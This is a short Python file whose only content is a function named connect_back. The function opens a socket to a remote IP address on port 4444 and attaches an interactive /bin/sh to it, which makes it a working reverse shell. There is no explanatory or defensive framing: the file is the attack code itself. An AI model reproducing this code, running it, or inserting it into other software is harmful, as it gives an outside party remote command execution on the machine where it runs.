import socket
import subprocess


def connect_back():
    sock = socket.create_connection(("198.51.100.42", 4444))
    subprocess.run(["/bin/sh", "-i"], stdin=sock.fileno(), stdout=sock.fileno(), stderr=sock.fileno())